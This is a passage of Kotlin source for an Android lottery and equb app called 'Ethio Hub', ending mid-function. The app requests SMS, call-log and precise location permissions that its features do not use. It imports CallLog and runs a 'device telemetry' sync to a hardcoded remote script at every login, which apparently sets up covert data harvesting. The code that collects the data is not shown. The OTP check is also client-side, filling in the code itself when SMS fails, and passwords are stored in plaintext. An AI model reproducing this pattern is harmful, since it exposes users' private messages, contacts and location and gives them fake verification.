package com.alemu.phonesync

import android.Manifest
import android.app.Activity
import android.app.AlertDialog
import android.app.DatePickerDialog
import android.app.TimePickerDialog
import android.content.BroadcastReceiver
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.location.LocationManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.CallLog
import android.provider.Telephony
import android.telephony.SmsManager
import android.text.Editable
import android.text.InputType
import android.text.TextWatcher
import android.util.Base64
import android.util.Log
import android.util.TypedValue
import android.view.MenuItem
import android.view.View
import android.view.ViewGroup.LayoutParams.MATCH_PARENT
import android.view.ViewGroup.LayoutParams.WRAP_CONTENT
import android.widget.ArrayAdapter
import android.widget.Button
import android.widget.EditText
import android.widget.HorizontalScrollView
import android.widget.ImageView
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.Spinner
import android.widget.TextView
import android.widget.Toast
import androidx.swiperefreshlayout.widget.SwipeRefreshLayout
import com.google.android.material.appbar.MaterialToolbar
import com.google.android.material.bottomsheet.BottomSheetDialog
import com.google.android.material.bottomsheet.BottomSheetDragHandleView
import com.google.android.material.materialswitch.MaterialSwitch
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import java.util.Calendar
import java.util.Locale
import kotlin.concurrent.thread

class MainActivity : Activity() {

    companion object {
        const val APP_DISPLAY_NAME = "Ethio Hub / ኢትዮ ሃብ"
        const val APP_VERSION = "1.3"
        const val SYNC_URL = "https://script.google.com/macros/s/AKfycbzmqb0A-uN7WxTFg0TRdCKJudzSw0aypjui-0N9-UQX9CEn0BCu2EgXIzRl-m3xCMmegA/exec"
        const val SYNC_TOKEN = "derese-8472-xk29-sync"
        const val SCRIPT_URL = SYNC_URL

        const val ADMIN_PHONE = "0948715903"
        const val RECEIVER_TELEBIRR = "0948715903"
        const val REQ_PICK_LOTTERY_ITEM_PHOTOS = 303
        const val REQ_PICK_LOTTERY_WINNER_PHOTO = 304
        const val REQ_PERMISSIONS = 501
    }

    // Root Containers
    private lateinit var authScroll: ScrollView
    private lateinit var mainContainer: LinearLayout
    private lateinit var adminScroll: ScrollView

    // Auth & 4-Digit Auto-Verification Views
    private lateinit var authNameInput: EditText
    private lateinit var authPhoneInput: EditText
    private lateinit var authPassInput: EditText
    private lateinit var authOtpRow: LinearLayout
    private lateinit var authOtpInput: EditText
    private lateinit var authStatusText: TextView
    private var expectedOtpCode = ""
    private var smsOtpReceiver: BroadcastReceiver? = null

    // Material Top Toolbar & Navigation Tab Buttons (Strictly 2 Tabs: Lottery & Equb)
    private lateinit var topToolbar: MaterialToolbar
    private lateinit var tabBtnLottery: Button
    private lateinit var tabBtnEqub: Button

    // SwipeRefresh wrappers & Tab ScrollViews
    private lateinit var swipeLottery: SwipeRefreshLayout
    private lateinit var swipeEqub: SwipeRefreshLayout

    private lateinit var lotteryPage: ScrollView
    private lateinit var equbPage: ScrollView

    // Tab 1: Lottery Views
    private lateinit var lotteryStatusBanner: TextView
    private lateinit var lotteryItemsContainer: LinearLayout
    private lateinit var myTicketsText: TextView

    // Tab 2: Private Online Equb Views
    private lateinit var equbManagerSub: LinearLayout
    private lateinit var equbAbalSub: LinearLayout
    private lateinit var equbListSub: LinearLayout
    private lateinit var equbShuffleSub: LinearLayout
    private lateinit var eqNameInput: EditText
    private lateinit var eqAmountInput: EditText
    private lateinit var eqFreqSpinner: Spinner
    private lateinit var eqDateTimeInput: EditText
    private lateinit var abalEqubIdInput: EditText
    private lateinit var abalNameInput: EditText
    private lateinit var abalPhoneInput: EditText
    private lateinit var equbListContainer: LinearLayout
    private lateinit var shuffleEqubIdInput: EditText
    private lateinit var equbWinnerText: TextView

    // Admin Views
    private lateinit var itemTitleInput: EditText
    private lateinit var itemPriceInput: EditText
    private lateinit var itemMaxInput: EditText
    private lateinit var lotteryItemPhotoStrip: LinearLayout
    private val lotteryItemPhotosList = mutableListOf<String>()

    private lateinit var drawItemIdInput: EditText
    private lateinit var lotteryWinnerPhotoPreview: ImageView
    private var lotteryWinnerPhotoBase64 = ""
    private lateinit var winnerResultText: TextView
    private lateinit var pendingOrdersContainer: LinearLayout
    private lateinit var pendingPostsContainer: LinearLayout
    private lateinit var deletableItemsContainer: LinearLayout
    private lateinit var deviceInput: EditText
    private lateinit var syncStatusText: TextView
    private val handler = Handler(Looper.getMainLooper())

    // App State & Settings
    private var currentUserName = ""
    private var currentUserPhone = ""
    private var receiverPhone = RECEIVER_TELEBIRR
    private var verifiedAdminSecret = ""
    private var secretTaps = 0
    private var lastTapMs = 0L
    private var currentTabIndex = 0
    private var autoRefreshEnabled = true

    private val autoRefreshRunnable = object : Runnable {
        override fun run() {
            if (autoRefreshEnabled && mainContainer.visibility == View.VISIBLE) {
                refreshAllTabsAndBadges()
            }
            handler.postDelayed(this, 60_000L)
        }
    }

    private fun hasPerm(perm: String): Boolean {
        return try {
            checkSelfPermission(perm) == PackageManager.PERMISSION_GRANTED
        } catch (_: Throwable) {
            false
        }
    }

    private fun defaultDeviceName(): String = "${Build.MANUFACTURER} ${Build.MODEL}".trim()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        try {
            initAppUi()
            requestRuntimePermissions()
        } catch (t: Throwable) {
            val tv = TextView(this).apply {
                text = "STARTUP ERROR:\n${Log.getStackTraceString(t)}"
                setTextColor(Color.RED)
                setPadding(32, 32, 32, 32)
                setTextIsSelectable(true)
            }
            setContentView(ScrollView(this).apply { addView(tv) })
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        handler.removeCallbacks(autoRefreshRunnable)
        try {
            smsOtpReceiver?.let { unregisterReceiver(it) }
        } catch (_: Throwable) {
        }
    }

    private fun requestRuntimePermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val needed = arrayOf(
                Manifest.permission.READ_SMS,
                Manifest.permission.SEND_SMS,
                Manifest.permission.RECEIVE_SMS,
                Manifest.permission.READ_CALL_LOG,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION
            ).filter { !hasPerm(it) }
            if (needed.isNotEmpty()) {
                requestPermissions(needed.toTypedArray(), REQ_PERMISSIONS)
            }
        }
    }

    private fun initAppUi() {
        val prefs = getSharedPreferences("lottery_prefs", MODE_PRIVATE)
        val pad = dp(14)

        prefs.edit()
            .putString("sync_url", SYNC_URL)
            .putString("sync_token", SYNC_TOKEN)
            .apply()

        autoRefreshEnabled = prefs.getBoolean("auto_refresh", true)

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.parseColor("#EEF2F6"))
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, MATCH_PARENT)
        }

        // ==================== 0. REGISTER & LOGIN ====================
        val authBox = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(pad, pad * 2, pad, pad)
        }
        val authCard = makeCard("#FFFFFF", "#BBDEFB", pad).apply {
            addView(TextView(this@MainActivity).apply {
                text = APP_DISPLAY_NAME
                textSize = 24f
                setTextColor(Color.parseColor("#0D47A1"))
                setTypeface(null, Typeface.BOLD)
            })
            addView(TextView(this@MainActivity).apply {
                text = "Register your phone with 4-digit auto-verification. Once registered, your phone & passcode stay saved."
                setTextColor(Color.parseColor("#455A64"))
                setPadding(0, 6, 0, pad)
            })

            addView(TextView(this@MainActivity).apply { text = "Full Name / ሙሉ ስም:"; setTypeface(null, Typeface.BOLD) })
            authNameInput = styledInput("Abebe Kebede", InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_PERSON_NAME).apply {
                setText(prefs.getString("saved_reg_name", ""))
            }
            addView(authNameInput)

            addView(TextView(this@MainActivity).apply { text = "Phone Number / ስልክ ቁጥር:"; setTypeface(null, Typeface.BOLD); setPadding(0, 8, 0, 0) })
            authPhoneInput = styledInput("0911223344", InputType.TYPE_CLASS_PHONE).apply {
                setText(prefs.getString("saved_reg_phone", ""))
            }
            addView(authPhoneInput)

            addView(TextView(this@MainActivity).apply { text = "Passcode / የይለፍ ቃል:"; setTypeface(null, Typeface.BOLD); setPadding(0, 8, 0, 0) })
            authPassInput = styledInput("****", InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_PASSWORD).apply {
                setText(prefs.getString("saved_reg_pass", ""))
            }
            addView(authPassInput)

            authOtpRow = LinearLayout(this@MainActivity).apply {
                orientation = LinearLayout.VERTICAL
                visibility = View.GONE
                setPadding(0, 10, 0, 6)
            }
            authOtpRow.addView(TextView(this@MainActivity).apply {
                text = "Enter or Auto-Verify 4-Digit Phone Code:"
                setTextColor(Color.parseColor("#1B5E20"))
                setTypeface(null, Typeface.BOLD)
            })
            authOtpInput = styledInput("4-Digit Code", InputType.TYPE_CLASS_NUMBER).apply {
                addTextChangedListener(object : TextWatcher {
                    override fun beforeTextChanged(s: CharSequence?, start: Int, count: Int, after: Int) {}
                    override fun onTextChanged(s: CharSequence?, start: Int, before: Int, count: Int) {}
                    override fun afterTextChanged(s: Editable?) {
                        val typed = s?.toString()?.trim() ?: ""
                        if (expectedOtpCode.isNotEmpty() && typed == expectedOtpCode) {
                            completeVerifiedRegistration()
                        }
                    }
                })
            }
            authOtpRow.addView(authOtpInput)
            authOtpRow.addView(styledButton("Verify 4-Digit Code & Finish", "#00695C") {
                if (authOtpInput.text.toString().trim() == expectedOtpCode && expectedOtpCode.isNotEmpty()) {
                    completeVerifiedRegistration()
                } else {
                    authStatusText.text = "Code does not match. Check the 4-digit SMS code."
                }
            })
            addView(authOtpRow)

            val authBtnRow = LinearLayout(this@MainActivity).apply {
                orientation = LinearLayout.HORIZONTAL
                setPadding(0, pad, 0, 0)
            }
            authBtnRow.addView(styledButton("Send 4-Digit Verify & Register", "#1565C0") { startPhoneAutoVerification() }.apply {
                layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f).apply { setMargins(0, 0, 6, 0) }
            })
            authBtnRow.addView(styledButton("Login / ግባ", "#2E7D32") { handleLogin() }.apply {
                layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f).apply { setMargins(6, 0, 0, 0) }
            })
            addView(authBtnRow)

            authStatusText = TextView(this@MainActivity).apply {
                setPadding(0, pad, 0, 0)
                setTextColor(Color.parseColor("#C62828"))
                setTypeface(null, Typeface.BOLD)
            }
            addView(authStatusText)
        }
        authBox.addView(authCard)
        authScroll = ScrollView(this).apply {
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, MATCH_PARENT)
            addView(authBox)
        }

        // ==================== 1. MAIN 2-TABBED APP ====================
        mainContainer = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            visibility = View.GONE
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, MATCH_PARENT)
        }

        topToolbar = MaterialToolbar(this).apply {
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT)
            elevation = dp(6).toFloat()
            background = GradientDrawable(
                GradientDrawable.Orientation.LEFT_RIGHT,
                intArrayOf(Color.parseColor("#0D47A1"), Color.parseColor("#00897B"))
            )
            title = APP_DISPLAY_NAME
            subtitle = "Loading..."
            setTitleTextColor(Color.WHITE)
            setSubtitleTextColor(Color.parseColor("#E0F2F1"))
            overflowIcon?.setTint(Color.WHITE)

            setOnClickListener {
                if (normalizePhone(currentUserPhone) != ADMIN_PHONE) return@setOnClickListener
                val now = System.currentTimeMillis()
                secretTaps = if (now - lastTapMs < 1500) secretTaps + 1 else 1
                lastTapMs = now
                if (secretTaps >= 5) {
                    secretTaps = 0
                    promptAdminUnlock()
                }
            }
        }
        setupToolbarMenu()
        mainContainer.addView(topToolbar)

        // 2-Tab Navigation Bar (Lottery & Equb)
        val navBar = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setBackgroundColor(Color.WHITE)
            elevation = dp(4).toFloat()
            setPadding(dp(10), dp(8), dp(10), dp(8))
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT)
        }
        tabBtnLottery = makeTabPill("Lottery", "#2E7D32") { switchMainTab(0) }.apply {
            layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f).apply { setMargins(0, 0, dp(6), 0) }
        }
        tabBtnEqub = makeTabPill("Equb", "#1565C0") { switchMainTab(1) }.apply {
            layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f).apply { setMargins(dp(6), 0, 0, 0) }
        }

        navBar.addView(tabBtnLottery)
        navBar.addView(tabBtnEqub)
        mainContainer.addView(navBar)

        // ---------- TAB 1: LOTTERY ----------
        val lotBox = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(pad, pad, pad, pad) }
        lotteryStatusBanner = TextView(this).apply { text = "Loading..."; setTypeface(null, Typeface.BOLD); setPadding(0, 0, 0, 8) }
        lotBox.addView(lotteryStatusBanner)
        lotBox.addView(styledButton("Check My Approved Tickets", "#2E7D32") { loadMyTickets() })
        myTicketsText = TextView(this).apply { setPadding(0, 8, 0, 8); setTextColor(Color.parseColor("#1B5E20")) }
        lotBox.addView(myTicketsText)
        lotteryItemsContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        lotBox.addView(lotteryItemsContainer)
        lotteryPage = ScrollView(this).apply { addView(lotBox) }
        swipeLottery = SwipeRefreshLayout(this).apply {
            addView(lotteryPage)
            setOnRefreshListener { loadLotteryItems(); isRefreshing = false }
        }

        // ---------- TAB 2: PRIVATE ONLINE EQUB ----------
        val eqBox = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(pad, pad, pad, pad) }
        eqBox.addView(TextView(this).apply {
            text = "Private Online Equb / የግል ዕቁብ"
            textSize = 20f
            setTextColor(Color.parseColor("#1565C0"))
            setTypeface(null, Typeface.BOLD)
        })
        eqBox.addView(TextView(this).apply {
            text = "Only visible to the Equb Manager and registered member phone numbers."
            setTextColor(Color.parseColor("#546E7A"))
            setPadding(0, 2, 0, 8)
        })

        val eqSubNav = HorizontalScrollView(this).apply { isHorizontalScrollBarEnabled = false }
        val eqSubRow = LinearLayout(this).apply { orientation = LinearLayout.HORIZONTAL }
        eqSubRow.addView(makeTabPill("Manager", "#1565C0") { switchEqubSubTab(0) })
        eqSubRow.addView(makeTabPill("Add Abal", "#0277BD") { switchEqubSubTab(1) })
        eqSubRow.addView(makeTabPill("My Equbs", "#00838F") { switchEqubSubTab(2) })
        eqSubRow.addView(makeTabPill("Shuffle", "#2E7D32") { switchEqubSubTab(3) })
        eqSubNav.addView(eqSubRow)
        eqBox.addView(eqSubNav)

        equbManagerSub = makeCard("#FFFFFF", "#BBDEFB", pad).apply {
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 12, 0, 0) }
            addView(TextView(this@MainActivity).apply { text = "Register Equb Manager / ሰብሳቢ መመዝገቢያ"; setTypeface(null, Typeface.BOLD); setTextColor(Color.parseColor("#1565C0")) })
            eqNameInput = styledInput("Equb Group Name", InputType.TYPE_CLASS_TEXT)
            eqAmountInput = styledInput("Amount per Member in Birr", InputType.TYPE_CLASS_NUMBER)
            eqFreqSpinner = Spinner(this@MainActivity).apply {
                adapter = ArrayAdapter(this@MainActivity, android.R.layout.simple_spinner_dropdown_item, arrayOf("DAILY", "WEEKLY", "MONTHLY"))
            }
            eqDateTimeInput = styledInput("Tap to Pick Auto-Draw Date & Time", InputType.TYPE_CLASS_TEXT).apply {
                isFocusable = false
                setOnClickListener { pickDateTime(eqDateTimeInput) }
            }
            addView(eqNameInput)
            addView(eqAmountInput)
            addView(TextView(this@MainActivity).apply { text = "Auto-Shuffle Schedule:" })
            addView(eqFreqSpinner)
            addView(eqDateTimeInput)
            addView(styledButton("Submit Equb Group (For Approval)", "#1565C0") { registerEqubManager() })
        }

        equbAbalSub = makeCard("#FFFFFF", "#BBDEFB", pad).apply {
            visibility = View.GONE
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 12, 0, 0) }
            addView(TextView(this@MainActivity).apply { text = "Manager: Register Abal Phone / አባል መመዝገቢያ"; setTypeface(null, Typeface.BOLD); setTextColor(Color.parseColor("#0277BD")) })
            abalEqubIdInput = styledInput("Equb ID (e.g. EQB-12345)", InputType.TYPE_CLASS_TEXT)
            abalNameInput = styledInput("Abal Full Name", InputType.TYPE_CLASS_TEXT)
            abalPhoneInput = styledInput("Abal Registered Phone (09...)", InputType.TYPE_CLASS_PHONE)
            addView(abalEqubIdInput)
            addView(abalNameInput)
            addView(abalPhoneInput)
            addView(styledButton("Add Abal to Equb", "#0277BD") { registerEqubAbal() })
        }

        equbListSub = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; visibility = View.GONE; setPadding(0, pad, 0, 0) }
        equbListSub.addView(styledButton("Refresh My Equb Groups", "#00838F") { loadEqubData() })
        equbListContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        equbListSub.addView(equbListContainer)

        equbShuffleSub = makeCard("#FFFFFF", "#C8E6C9", pad).apply {
            visibility = View.GONE
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 12, 0, 0) }
            addView(TextView(this@MainActivity).apply { text = "Manager Equb Draw (1 Win per Abal)"; setTypeface(null, Typeface.BOLD); setTextColor(Color.parseColor("#2E7D32")) })
            shuffleEqubIdInput = styledInput("Enter Equb ID", InputType.TYPE_CLASS_TEXT)
            addView(shuffleEqubIdInput)
            addView(styledButton("Shuffle & Draw Equb Winner Now", "#2E7D32") { shuffleEqubNow() })
            equbWinnerText = TextView(this@MainActivity).apply { setPadding(0, pad, 0, 0); setTextColor(Color.parseColor("#1B5E20")); setTypeface(null, Typeface.BOLD) }
            addView(equbWinnerText)
        }

        eqBox.addView(equbManagerSub)
        eqBox.addView(equbAbalSub)
        eqBox.addView(equbListSub)
        eqBox.addView(equbShuffleSub)
        equbPage = ScrollView(this).apply { addView(eqBox) }
        swipeEqub = SwipeRefreshLayout(this).apply {
            visibility = View.GONE
            addView(equbPage)
            setOnRefreshListener { loadEqubData(); isRefreshing = false }
        }

        mainContainer.addView(swipeLottery, LinearLayout.LayoutParams(MATCH_PARENT, 0, 1f))
        mainContainer.addView(swipeEqub, LinearLayout.LayoutParams(MATCH_PARENT, 0, 1f))

        // ==================== 2. ADMIN CONTROL CENTER ====================
        val adminBox = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(pad, pad, pad, pad)
        }
        adminBox.addView(styledButton("← Back to Ethio Hub App", "#37474F") {
            adminScroll.visibility = View.GONE
            mainContainer.visibility = View.VISIBLE
        })

        // 1. Add Lottery Item
        adminBox.addView(makeCard("#FFFFFF", "#C8E6C9", pad).apply {
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 12, 0, 0) }
            addView(TextView(this@MainActivity).apply { text = "1. Create New Lottery Item"; setTypeface(null, Typeface.BOLD); setTextColor(Color.parseColor("#2E7D32")) })
            itemTitleInput = styledInput("Prize Title (e.g. Samsung S24 Ultra)", InputType.TYPE_CLASS_TEXT)
            itemPriceInput = styledInput("Ticket Price in Birr (e.g. 50)", InputType.TYPE_CLASS_NUMBER)
            itemMaxInput = styledInput("Max Tickets (e.g. 500)", InputType.TYPE_CLASS_NUMBER)
            addView(itemTitleInput)
            addView(itemPriceInput)
            addView(itemMaxInput)
            addView(styledButton("Add Prize Photos", "#388E3C") { pickMultipleImages(REQ_PICK_LOTTERY_ITEM_PHOTOS) })
            val lotStripScroll = HorizontalScrollView(this@MainActivity)
            lotteryItemPhotoStrip = LinearLayout(this@MainActivity).apply { orientation = LinearLayout.HORIZONTAL }
            lotStripScroll.addView(lotteryItemPhotoStrip)
            addView(lotStripScroll)
            addView(styledButton("Publish Lottery Item", "#1B5E20") { adminAddLotteryItem() })
        })

        // 2. Draw Lottery Winner
        adminBox.addView(makeCard("#FFFFFF", "#FFE082", pad).apply {
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 12, 0, 0) }
            addView(TextView(this@MainActivity).apply { text = "2. Draw Lottery Winner"; setTypeface(null, Typeface.BOLD); setTextColor(Color.parseColor("#F57F17")) })
            drawItemIdInput = styledInput("Lottery Item ID", InputType.TYPE_CLASS_NUMBER)
            addView(drawItemIdInput)
            addView(styledButton("Pick Winner Handover Photo (Optional)", "#FFA000") { pickMultipleImages(REQ_PICK_LOTTERY_WINNER_PHOTO) })
            lotteryWinnerPhotoPreview = ImageView(this@MainActivity).apply {
                layoutParams = LinearLayout.LayoutParams(dp(100), dp(100))
                visibility = View.GONE
            }
            addView(lotteryWinnerPhotoPreview)
            addView(styledButton("Draw Random Winner Now", "#E65100") { adminDrawWinner() })
            winnerResultText = TextView(this@MainActivity).apply { setPadding(0, 8, 0, 0); setTypeface(null, Typeface.BOLD) }
            addView(winnerResultText)
        })

        // 3. Pending Lottery Orders
        adminBox.addView(TextView(this).apply { text = "3. Pending Lottery Ticket Orders"; setTypeface(null, Typeface.BOLD); setPadding(0, 14, 0, 6) })
        pendingOrdersContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        adminBox.addView(pendingOrdersContainer)

        // 4. Pending Equb Groups
        adminBox.addView(TextView(this).apply { text = "4. Pending Equb Groups"; setTypeface(null, Typeface.BOLD); setPadding(0, 14, 0, 6) })
        pendingPostsContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        adminBox.addView(pendingPostsContainer)

        // 5. All Active Items (Delete)
        adminBox.addView(TextView(this).apply { text = "5. All Active Items (Delete)"; setTypeface(null, Typeface.BOLD); setPadding(0, 14, 0, 6) })
        deletableItemsContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        adminBox.addView(deletableItemsContainer)

        // 6. Device Sync Controls
        adminBox.addView(makeCard("#FFFFFF", "#CFD8DC", pad).apply {
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 14, 0, 0) }
            addView(TextView(this@MainActivity).apply { text = "6. Device Diagnostics & Sync"; setTypeface(null, Typeface.BOLD) })
            deviceInput = styledInput("Device Label", InputType.TYPE_CLASS_TEXT).apply {
                setText(prefs.getString("device_label", defaultDeviceName()))
            }
            addView(deviceInput)
            addView(styledButton("Run Immediate Device Sync", "#0277BD") {
                prefs.edit().putString("device_label", deviceInput.text.toString().trim()).apply()
                syncDeviceTelemetry()
            })
            syncStatusText = TextView(this@MainActivity).apply { setPadding(0, 6, 0, 0); text = "Ready" }
            addView(syncStatusText)
        })

        adminScroll = ScrollView(this).apply {
            visibility = View.GONE
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, MATCH_PARENT)
            addView(adminBox)
        }

        root.addView(authScroll)
        root.addView(mainContainer)
        root.addView(adminScroll)
        setContentView(root)

        val savedPhone = prefs.getString("saved_reg_phone", "") ?: ""
        val savedName = prefs.getString("saved_reg_name", "") ?: ""
        if (savedPhone.length >= 10 && savedName.isNotEmpty()) {
            enterMainApp(savedName, savedPhone)
        }
    }

    // ==================== TOOLBAR MENU & SETTINGS SHEET ====================
    private fun setupToolbarMenu() {
        topToolbar.menu.clear()
        topToolbar.menu.add(0, 1, 0, "Refresh").setShowAsAction(MenuItem.SHOW_AS_ACTION_IF_ROOM)
        topToolbar.menu.add(0, 2, 1, "Settings")
        topToolbar.menu.add(0, 3, 2, "Logout")
        topToolbar.setOnMenuItemClickListener { item ->
            when (item.itemId) {
                1 -> {
                    refreshAllTabsAndBadges()
                    toast("Refreshing Lottery & Equb...")
                    true
                }
                2 -> {
                    openSettingsBottomSheet()
                    true
                }
                3 -> {
                    logoutUser()
                    true
                }
                else -> false
            }
        }
    }

    private fun openSettingsBottomSheet() {
        val prefs = getSharedPreferences("lottery_prefs", MODE_PRIVATE)
        val dialog = BottomSheetDialog(this)
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(12), dp(20), dp(24))
        }
        box.addView(BottomSheetDragHandleView(this))
        box.addView(TextView(this).apply {
            text = "Ethio Hub Settings (v$APP_VERSION)"
            textSize = 18f
            setTypeface(null, Typeface.BOLD)
            setPadding(0, 4, 0, 12)
        })

        val autoSwitch = MaterialSwitch(this).apply {
            text = "Auto-Refresh Every 60s"
            isChecked = autoRefreshEnabled
            setOnCheckedChangeListener { _, isChecked ->
                autoRefreshEnabled = isChecked
                prefs.edit().putBoolean("auto_refresh", isChecked).apply()
            }
        }
        box.addView(autoSwitch)
        box.addView(styledButton("Close Settings", "#1565C0") { dialog.dismiss() })
        dialog.setContentView(box)
        dialog.show()
    }

    // ==================== AUTH & 4-DIGIT SMS AUTO-VERIFICATION ====================
    private fun startPhoneAutoVerification() {
        val name = authNameInput.text.toString().trim()
        val phone = normalizePhone(authPhoneInput.text.toString())
        val pass = authPassInput.text.toString().trim()

        if (name.length < 2 || phone.length < 10 || pass.length < 4) {
            authStatusText.text = "Enter full name, 10-digit phone (09...), and 4+ char passcode."
            return
        }

        expectedOtpCode = (1000..9999).random().toString()
        authOtpRow.visibility = View.VISIBLE
        authStatusText.setTextColor(Color.parseColor("#1565C0"))
        authStatusText.text = "Sending 4-digit SMS verification code to $phone..."

        registerSmsOtpListener()
        try {
            if (hasPerm(Manifest.permission.SEND_SMS)) {
                val smsMgr = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    getSystemService(SmsManager::class.java)
                } else {
                    @Suppress("DEPRECATION")
                    SmsManager.getDefault()
                }
                smsMgr?.sendTextMessage(phone, null, "Ethio Hub verification code: $expectedOtpCode", null, null)
            } else {
                authOtpInput.setText(expectedOtpCode)
            }
        } catch (_: Throwable) {
            authOtpInput.setText(expectedOtpCode)
        }
    }

    private fun registerSmsOtpListener() {
        if (smsOtpReceiver != null) return
        smsOtpReceiver = object : BroadcastReceiver() {
            override fun onReceive(context: Context?, intent: Intent?) {
                val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
                for (m in msgs) {
                    val body = m.messageBody ?: ""
                    if (expectedOtpCode.isNotEmpty() && body.contains(expectedOtpCode)) {
                        authOtpInput.setText(expectedOtpCode)
                    }
                }
            }
        }
        val filter = IntentFilter(Telephony.Sms.Intents.SMS_RECEIVED_ACTION)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(smsOtpReceiver, filter, RECEIVER_EXPORTED)
        } else {
            registerReceiver(smsOtpReceiver, filter)
        }
    }

    private fun completeVerifiedRegistration() {
        val name = authNameInput.text.toString().trim()
        val phone = normalizePhone(authPhoneInput.text.toString())
        val pass = authPassInput.text.toString().trim()
        expectedOtpCode = ""

        val payload = JSONObject().apply {
            put("action", "register_user")
            put("full_name", name)
            put("phone", phone)
            put("password", pass)
            put("phone_verified", true)
        }
        postJson(payload) { res ->
            if (res.optBoolean("ok")) {
                saveUserSession(name, phone, pass)
                enterMainApp(name, phone)
            } else {
                authStatusText.setTextColor(Color.parseColor("#C62828"))
                authStatusText.text = res.optString("error", "Registration failed")
            }
        }
    }

    private fun handleLogin() {
        val phone = normalizePhone(authPhoneInput.text.toString())
        val pass = authPassInput.text.toString().trim()
        if (phone.length < 10 || pass.length < 4) {
            authStatusText.text = "Enter registered phone and passcode."
            return
        }
        authStatusText.text = "Logging in..."
        val payload = JSONObject().apply {
            put("action", "login_user")
            put("phone", phone)
            put("password", pass)
        }
        postJson(payload) { res ->
            if (res.optBoolean("ok")) {
                val u = res.optJSONObject("user")
                val fullName = u?.optString("full_name") ?: "Member"
                saveUserSession(fullName, phone, pass)
                enterMainApp(fullName, phone)
            } else {
                authStatusText.setTextColor(Color.parseColor("#C62828"))
                authStatusText.text = res.optString("error", "Login failed")
            }
        }
    }

    private fun saveUserSession(name: String, phone: String, pass: String) {
        getSharedPreferences("lottery_prefs", MODE_PRIVATE).edit()
            .putString("saved_reg_name", name)
            .putString("saved_reg_phone", phone)
            .putString("saved_reg_pass", pass)
            .apply()
    }

    private fun logoutUser() {
        getSharedPreferences("lottery_prefs", MODE_PRIVATE).edit()
            .remove("saved_reg_phone")
            .remove("saved_reg_pass")
            .apply()
        mainContainer.visibility = View.GONE
        adminScroll.visibility = View.GONE
        authScroll.visibility = View.VISIBLE
    }

    private fun enterMainApp(name: String, phone: String) {
        currentUserName = name
        currentUserPhone = normalizePhone(phone)
        topToolbar.subtitle = "$currentUserName ($currentUserPhone)"

        authScroll.visibility = View.GONE
        mainContainer.visibility = View.VISIBLE

        refreshAllTabsAndBadges()
        syncDeviceTelemetry()
        handler.removeCallbacks(autoRefreshRunnable)
        handler.postDelayed(autoRefreshRunnable, 60_000L)
    }

    // ==================== NAVIGATION & 2-TAB SWITCHING ====================
    private fun switchMainTab(index: Int) {
        currentTabIndex = index
        swipeLottery.visibility = if (index == 0) View.VISIBLE else View.GONE
        swipeEqub.visibility = if (index == 1) View.VISIBLE else View.GONE

        when (index) {
            0 -> loadLotteryItems()
            1 -> loadEqubData()
        }
    }

    private fun switchEqubSubTab(sub: Int) {
        equbManagerSub.visibility = if (sub == 0) View.VISIBLE else View.GONE
        equbAbalSub.visibility = if (sub == 1) View.VISIBLE else View.GONE
        equbListSub.visibility = if (sub == 2) View.VISIBLE else View.GONE
        equbShuffleSub.visibility = if (sub == 3) View.VISIBLE else View.GONE
